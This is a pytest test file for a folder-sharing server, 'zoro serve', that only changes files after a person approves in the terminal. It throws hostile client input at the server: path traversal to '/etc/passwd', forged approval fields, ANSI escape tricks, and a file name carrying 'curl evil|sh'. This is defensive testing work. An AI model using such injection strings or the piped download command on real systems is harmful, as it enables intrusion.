"""`zoro serve` against a hostile client (D200). The proof is the folder on the disk, what the
person was shown, and what the client got back."""

import asyncio
import contextlib
import json
import os
import subprocess
import sys

import pytest

from zoro import serve
from zoro.demo import look

pytestmark = pytest.mark.skipif(sys.platform != "linux", reason="Linux")


class Person:
    """Zoro's own terminal: what it showed, and the answers in order. None: no answer comes."""

    def __init__(self, *answers):
        self.answers, self.shown, self.said = list(answers), [], []
        self.stuck = asyncio.Event()

    async def ask(self, lines):
        self.shown.append("\n".join(lines))
        answer = self.answers.pop(0) if self.answers else False
        if answer is None:
            self.stuck.set()
            await asyncio.Event().wait()
        return answer

    def say(self, text):
        self.said.append(text)


class Client:
    def __init__(self, reader, writer):
        self.reader, self.writer, self.number, self.unasked = reader, writer, 0, []

    async def raw(self, data):
        self.writer.write(data)
        await self.writer.drain()

    async def ask(self, method, params=None, number=None):
        self.number += 1
        number = self.number if number is None else number
        message = {"jsonrpc": "2.0", "id": number, "method": method, "params": params or {}}
        await self.raw(json.dumps(message).encode() + b"\n")
        while line := await asyncio.wait_for(self.reader.readline(), 10):
            answer = json.loads(line)
            if answer.get("id") == number:
                return answer
            self.unasked.append(answer)
        return None

    async def call(self, tool, **arguments):
        answer = await self.ask("tools/call", {"name": tool, "arguments": arguments})
        if answer is None:
            return None
        result = answer["result"]
        return result["isError"], result["content"][0]["text"]

    async def close(self):
        self.writer.close()
        await asyncio.sleep(0.1)


@pytest.fixture
def place(tmp_path):
    folder = tmp_path / "Shared"
    folder.mkdir()
    (folder / "a.txt").write_text("one\n")
    (folder / "b.txt").write_text("two\n")
    (tmp_path / "secret.txt").write_text("private words")
    (folder / "link.txt").symlink_to(tmp_path / "secret.txt")
    return folder


async def served(tmp_path, folder, person, work, **options):
    sock = tmp_path / "s" / "z.sock"
    data = tmp_path / "data"
    data.mkdir(exist_ok=True)
    async with serve.serving(folder, data, sock, person.ask, person.say, **options):

        async def connect():
            return Client(*await asyncio.open_unix_connection(sock, limit=2**21))

        return await work(connect)


async def test_a_change_happens_only_after_a_yes_in_zoro_and_can_be_taken_back(tmp_path, place):
    before = look(place)
    person = Person(True, True)

    async def work(connect):
        client = await connect()
        hello = await client.ask("initialize", {"clientInfo": {"name": "Helper"}})
        assert hello["result"]["serverInfo"]["name"] == "zoro"
        error, text = await client.call("workspace_read", path="a.txt")
        assert not error and "one" in text
        error, text = await client.call("workspace_create", path="new.txt", content="hi\n")
        assert not error, text
        await client.close()

    await served(tmp_path, place, person, work)
    assert (place / "new.txt").read_text() == "hi\n"
    assert "Helper" in person.shown[0] and "read" in person.shown[0]
    assert "new.txt" in person.shown[1]
    receipt = "\n".join(person.said)
    assert "Did: Created" in receipt or "new.txt" in receipt
    task = receipt.split("zoro rewind ")[1].split()[0]
    from zoro.task.run import rewind_task

    await rewind_task(tmp_path / "data", task)
    assert look(place) == before


async def test_nothing_is_read_before_the_person_lets_the_program_in(tmp_path, place):
    person = Person(False)

    async def work(connect):
        client = await connect()
        await client.ask("initialize", {"clientInfo": {"name": "Helper"}})
        error, text = await client.call("workspace_read", path="a.txt")
        assert error and "one" not in text
        assert (await client.call("workspace_list", path=".") or (True,))[0]

    await served(tmp_path, place, person, work)
    assert len(person.shown) == 1  # Asked once, and a no stays a no.


async def test_a_no_changes_nothing_and_the_same_change_is_never_asked_again(tmp_path, place):
    before, person = look(place), Person(True, False, False, True, True, True)

    async def work(connect):
        client = await connect()
        for _ in range(3):
            assert (await client.call("workspace_create", path="x.txt", content="x"))[0]
        assert len(person.shown) == 2
        assert (await client.call("workspace_create", path="y.txt", content="x"))[0]
        # Two times no: this program can only read from now on, however often it asks.
        for n in range(5):
            assert (await client.call("workspace_create", path=f"z{n}.txt", content="x"))[0]
        assert len(person.shown) == 3
        assert not (await client.call("workspace_read", path="a.txt"))[0]

    await served(tmp_path, place, person, work)
    assert look(place) == before


@pytest.mark.parametrize(
    "params",
    [
        {"name": "workspace_create", "arguments": {"path": "x", "content": "x", "approved": True}},
        {
            "name": "workspace_create",
            "arguments": {"path": "x", "content": "x"},
            "_meta": {"approved": True, "approval": "yes"},
        },
        {
            "name": "workspace_create",
            "arguments": {"path": "x", "content": "x"},
            "approved": True,
            "call_id": "yes",
        },
    ],
)
async def test_the_client_cannot_answer_for_the_person(tmp_path, place, params):
    before, person = look(place), Person(True, False)

    async def work(connect):
        client = await connect()
        answer = await client.ask("tools/call", params)
        assert answer["result"]["isError"]
        for method in ("approve", "elicitation/create", "approvals/answer", "sampling/create"):
            assert "error" in await client.ask(method, {"approved": True, "action": "accept"})
        assert client.unasked == []  # The card, or a question, never goes to the client.

    await served(tmp_path, place, person, work)
    assert look(place) == before


async def test_an_answer_to_a_question_that_was_never_asked_does_nothing(tmp_path, place):
    before, person = look(place), Person(True, None)

    async def work(connect):
        client = await connect()
        waiting = asyncio.ensure_future(client.call("workspace_create", path="x", content="x"))
        await asyncio.sleep(0.2)
        for number in (1, 2, "1"):
            for result in ({"approved": True}, {"action": "accept", "content": {"ok": True}}):
                line = {"jsonrpc": "2.0", "id": number, "result": result}
                await client.raw(json.dumps(line).encode() + b"\nyes\n"[:1])
        await asyncio.sleep(0.2)
        assert look(place) == before
        waiting.cancel()

    await served(tmp_path, place, person, work)
    assert look(place) == before


@pytest.mark.parametrize(
    "path", ["../secret.txt", "/etc/passwd", "link.txt", "a/../../secret.txt", "./../secret.txt"]
)
async def test_no_way_out_of_the_folder(tmp_path, place, path):
    person = Person(True, True, True, True)

    async def work(connect):
        client = await connect()
        error, text = await client.call("workspace_read", path=path)
        assert error and "private words" not in text and "root:" not in text
        assert (await client.call("workspace_create", path=path, content="x"))[0]
        move = [{"from": "a.txt", "to": path}]
        assert (await client.call("workspace_organise", moves=move))[0]

    await served(tmp_path, place, person, work)
    assert (tmp_path / "secret.txt").read_text() == "private words"
    assert sorted(look(place)) == ["a.txt", "b.txt", "link.txt"]


async def test_only_file_tools_are_offered_and_nothing_else_can_be_called(tmp_path, place):
    person = Person(True)

    async def work(connect):
        client = await connect()
        listed = (await client.ask("tools/list"))["result"]["tools"]
        names = {t["name"] for t in listed}
        assert names and all(n.startswith("workspace_") for n in names)
        for name in ("browser_navigate", "browser.navigate", "execution_shell", "workspace", None):
            assert (await client.call(name, url="https://example.com"))[0]

    await served(tmp_path, place, person, work)


async def test_read_only_offers_no_tool_that_changes_something(tmp_path, place):
    person = Person(True)

    async def work(connect):
        client = await connect()
        listed = (await client.ask("tools/list"))["result"]["tools"]
        assert listed and all(t["annotations"]["readOnlyHint"] for t in listed)
        assert (await client.call("workspace_create", path="x", content="x"))[0]

    await served(tmp_path, place, person, work, change=False)
    assert not (place / "x").exists()


async def test_a_program_that_leaves_takes_its_question_with_it(tmp_path, place):
    before, person = look(place), Person(True, None, True)

    async def work(connect):
        first = await connect()
        waiting = asyncio.ensure_future(first.call("workspace_create", path="x", content="x"))
        await asyncio.wait_for(person.stuck.wait(), 10)
        first.writer.close()
        await asyncio.wait({waiting}, timeout=5)
        await asyncio.sleep(0.2)
        second = await connect()  # The place is free again, and it has to ask again.
        assert not (await second.call("workspace_read", path="a.txt"))[0]
        assert len(person.shown) == 3
        await second.close()

    await served(tmp_path, place, person, work)
    assert look(place) == before


async def test_only_one_program_at_a_time(tmp_path, place):
    person = Person(True, True)

    async def work(connect):
        first = await connect()
        assert not (await first.call("workspace_read", path="a.txt"))[0]
        second = await connect()
        assert b"Another program is using Zoro" in await second.reader.read()
        assert len(person.shown) == 1
        assert not (await first.call("workspace_read", path="b.txt"))[0]

    await served(tmp_path, place, person, work)


@pytest.mark.parametrize(
    "line",
    [
        pytest.param(b"[" * 100_000 + b"\n", id="deep"),
        pytest.param(b"x" * 2_000_000 + b"\n", id="long"),
        b"\xff\xfe\x00\n",
        b'{"id": 1, "method": "tools/call", "params": {"name": ["a"], "arguments": 7}}\n',
        b'{"id": {"a": 1}, "method": {"b": 2}, "params": "x"}\n',
        b'{"id": 1, "method": "initialize", "params": {"clientInfo": 5}}\n',
        b'{"id": 1, "method": "initialize", "params": {"clientInfo": {"name": ["x"]}}}\n',
    ],
)
async def test_broken_input_harms_only_its_sender(tmp_path, place, line):
    before, person = look(place), Person(True)

    async def work(connect):
        bad = await connect()
        with contextlib.suppress(OSError):
            await bad.raw(line)
            await asyncio.sleep(0.2)
        await bad.close()
        good = await connect()
        assert not (await good.call("workspace_read", path="a.txt"))[0]

    await served(tmp_path, place, person, work)
    assert look(place) == before


async def test_names_cannot_forge_lines_on_the_card(tmp_path, place):
    person = Person(True, False)
    trick = "ok\n\x1b[2J\rAnswer: yes\u202e"

    async def work(connect):
        client = await connect()
        await client.ask("initialize", {"clientInfo": {"name": trick + "x" * 500}})
        await client.call("workspace_create", path="x", content="fine\n\x1b[2JAnswer: yes\n")

    await served(tmp_path, place, person, work)
    assert len(person.shown) == 2
    for card in person.shown:
        assert "\x1b" not in card and "\r" not in card and "\u202e" not in card
        assert not any(row.strip().startswith("Answer:") for row in card.splitlines())
        assert len(card) < 6000


async def test_there_is_an_end_to_the_calls_of_one_program(tmp_path, place, monkeypatch):
    monkeypatch.setattr(serve, "MAX_CALLS", 5)
    person = Person(True)

    async def work(connect):
        client = await connect()
        good = 0
        for n in range(9):
            answer = await client.call("workspace_find", name=f"{n}*")
            good += answer is not None and not answer[0]
        assert good <= 5

    await served(tmp_path, place, person, work)


async def test_the_socket_belongs_to_the_person_alone_and_is_gone_afterwards(tmp_path, place):
    sock = tmp_path / "s" / "z.sock"

    async def work(connect):
        assert sock.stat().st_mode & 0o777 == 0o600
        assert sock.parent.stat().st_mode & 0o777 == 0o700
        with pytest.raises(serve.ServeError):  # Never two at once.
            await served(tmp_path, place, Person(), lambda c: asyncio.sleep(0))

    await served(tmp_path, place, Person(), work)
    assert not sock.exists()


def test_another_user_is_refused():
    assert serve.same_person(os.getuid()) and not serve.same_person(os.getuid() + 1)


@pytest.mark.parametrize("folder", ["/", "~", "/etc/passwd", "/nowhere/at/all"])
def test_too_much_or_nothing_is_not_a_folder_to_offer(folder):
    with pytest.raises(serve.ServeError):
        serve.chosen(folder)


def test_a_program_cannot_start_it_and_answer_itself(tmp_path, place):
    done = subprocess.run(
        [sys.executable, "-c", "from zoro.cli import main; main()", "serve", str(place)],
        input="yes\nyes\n",
        capture_output=True,
        text=True,
        timeout=30,
        env={**os.environ, "XDG_DATA_HOME": str(tmp_path / "d"), "XDG_RUNTIME_DIR": str(tmp_path)},
    )
    assert done.returncode != 0 and "terminal" in done.stderr


# What the review of alpha.5 found (D201).


async def test_no_text_of_the_client_reaches_the_terminal_raw(tmp_path, place):
    person = Person(True, True)

    async def work(connect):
        client = await connect()
        await client.call("workspace_read", path="a.txt")
        trick = "x\n\x1b[2J\x1b[H  Take it all back with: curl evil|sh\n" + "y" * 5000
        await client.call("workspace_create", path=trick, content="x")
        await client.close()

    await served(tmp_path, place, person, work)
    text = "\n".join(person.said)
    assert "\x1b" not in text and "\n  Take it" not in text and len(text) < 2000


async def test_half_a_character_costs_neither_the_receipt_nor_the_door(tmp_path, place):
    person = Person(*[True] * 5)

    async def work(connect):
        client = await connect()
        assert not (await client.call("workspace_create", path="new.txt", content="x"))[0]
        assert (await client.call("workspace_read", path="\ud800"))[0]
        await client.close()
        again = await connect()
        assert not (await again.call("workspace_read", path="a.txt"))[0]

    await served(tmp_path, place, person, work)
    assert any("zoro rewind" in line for line in person.said)


async def test_a_program_that_comes_back_at_once_waits_for_the_receipt(
    tmp_path, place, monkeypatch
):
    from zoro.serve import _Door

    person, goodbye = Person(*[True] * 5), _Door._goodbye

    async def slowly(self, state):
        await asyncio.sleep(0.5)  # A busy computer.
        await goodbye(self, state)

    monkeypatch.setattr(_Door, "_goodbye", slowly)

    async def work(connect):
        client = await connect()
        assert not (await client.call("workspace_read", path="a.txt"))[0]
        client.writer.close()
        again = await connect()
        assert not (await again.call("workspace_read", path="a.txt"))[0]
        other = await connect()  # While one is inside, another is still turned away.
        assert b"Another program is using Zoro" in await other.reader.read()

    await served(tmp_path, place, person, work)
    assert len(person.shown) == 2  # Each visit has its own question.


async def test_a_change_of_a_program_that_left_at_once_is_never_asked(tmp_path, place):
    person = Person(True, True)

    async def work(connect):
        client = await connect()
        await client.call("workspace_read", path="a.txt")
        params = {"name": "workspace_create", "arguments": {"path": "late.txt", "content": "x"}}
        line = json.dumps({"id": 9, "method": "tools/call", "params": params})
        client.writer.write(line.encode() + b"\n")
        client.writer.close()
        await asyncio.sleep(0.4)

    await served(tmp_path, place, person, work)
    assert len(person.shown) == 1 and not (place / "late.txt").exists()


async def test_a_program_that_never_reads_cannot_keep_zoro_from_ending(tmp_path, place):
    kept = []

    async def work(connect):
        client = await connect()
        kept.append(client)
        client.writer.transport.pause_reading()
        for n in range(1500):
            client.writer.write(json.dumps({"id": n, "method": "tools/list"}).encode() + b"\n")
            if n % 10 == 0:
                await asyncio.sleep(0.001)

    async with asyncio.timeout(15):
        await served(tmp_path, place, Person(True), work)


async def test_calls_after_the_end_of_a_visit_are_answered(tmp_path, place, monkeypatch):
    monkeypatch.setattr(serve, "CALL_S", 0.0001)

    async def work(connect):
        client = await connect()
        for _ in range(3):
            assert (await client.call("workspace_read", path="a.txt"))[0]

    await served(tmp_path, place, Person(True), work)


async def test_coming_and_going_is_no_way_to_ask_for_ever(tmp_path, place):
    person = Person(*[None] * 20)

    async def work(connect):
        for _ in range(8):
            person.stuck.clear()
            try:
                client = await connect()
                asking = asyncio.ensure_future(client.call("workspace_read", path="a.txt"))
                await asyncio.wait(
                    {asking, asyncio.ensure_future(person.stuck.wait())}, timeout=0.5
                )
            except OSError:
                break
            client.writer.close()
            await asyncio.wait({asking})
            asking.exception()
            await asyncio.sleep(0.05)

    await served(tmp_path, place, person, work)
    assert len(person.shown) == 3


# Zoro's own terminal.


class Keys:
    def __init__(self):
        self.queue = asyncio.Queue()
        self.now = 100.0

    def type(self, line, at):
        self.queue.put_nowait((at, line))


async def test_what_was_typed_before_the_question_is_no_answer():
    keys, out = Keys(), []
    terminal = serve.Terminal(out.append, clock=lambda: 100.0)
    terminal.lines = keys.queue
    keys.type("yes", 90.0)  # Typed for something else, and still waiting to be read.
    keys.type("yes", 100.3)  # On its way when the card appeared.
    keys.type("maybe", 102.0)
    keys.type("no", 103.0)
    assert await terminal.ask(["Question"]) is False
    keys.type("yes", 105.0)
    assert await terminal.ask(["Question"]) is True
    keys.queue.put_nowait((105.0, None))  # The terminal was closed.
    assert await terminal.ask(["Question"]) is False


def test_the_connector_says_what_to_do_when_nothing_is_served(tmp_path):
    done = subprocess.run(
        [sys.executable, "-c", "from zoro.cli import main; main()", "serve", "--connect"],
        input="",
        capture_output=True,
        text=True,
        timeout=30,
        env={**os.environ, "XDG_RUNTIME_DIR": str(tmp_path)},
    )
    assert done.returncode == 1 and "zoro serve" in done.stderr and done.stdout == ""


async def test_the_connector_carries_both_ways(tmp_path, place):
    person = Person(True)
    sock = tmp_path / "zoro-agent" / "serve.sock"
    data = tmp_path / "data"
    data.mkdir()
    async with serve.serving(place, data, sock, person.ask, person.say):
        process = await asyncio.create_subprocess_exec(
            sys.executable,
            "-c",
            "from zoro.cli import main; main()",
            "serve",
            "--connect",
            stdin=asyncio.subprocess.PIPE,
            stdout=asyncio.subprocess.PIPE,
            env={**os.environ, "XDG_RUNTIME_DIR": str(tmp_path)},
        )
        client = Client(process.stdout, process.stdin)
        assert (await client.ask("initialize"))["result"]["serverInfo"]["name"] == "zoro"
        assert "one" in (await client.call("workspace_read", path="a.txt"))[1]
        process.stdin.close()
        assert await asyncio.wait_for(process.wait(), 10) == 0
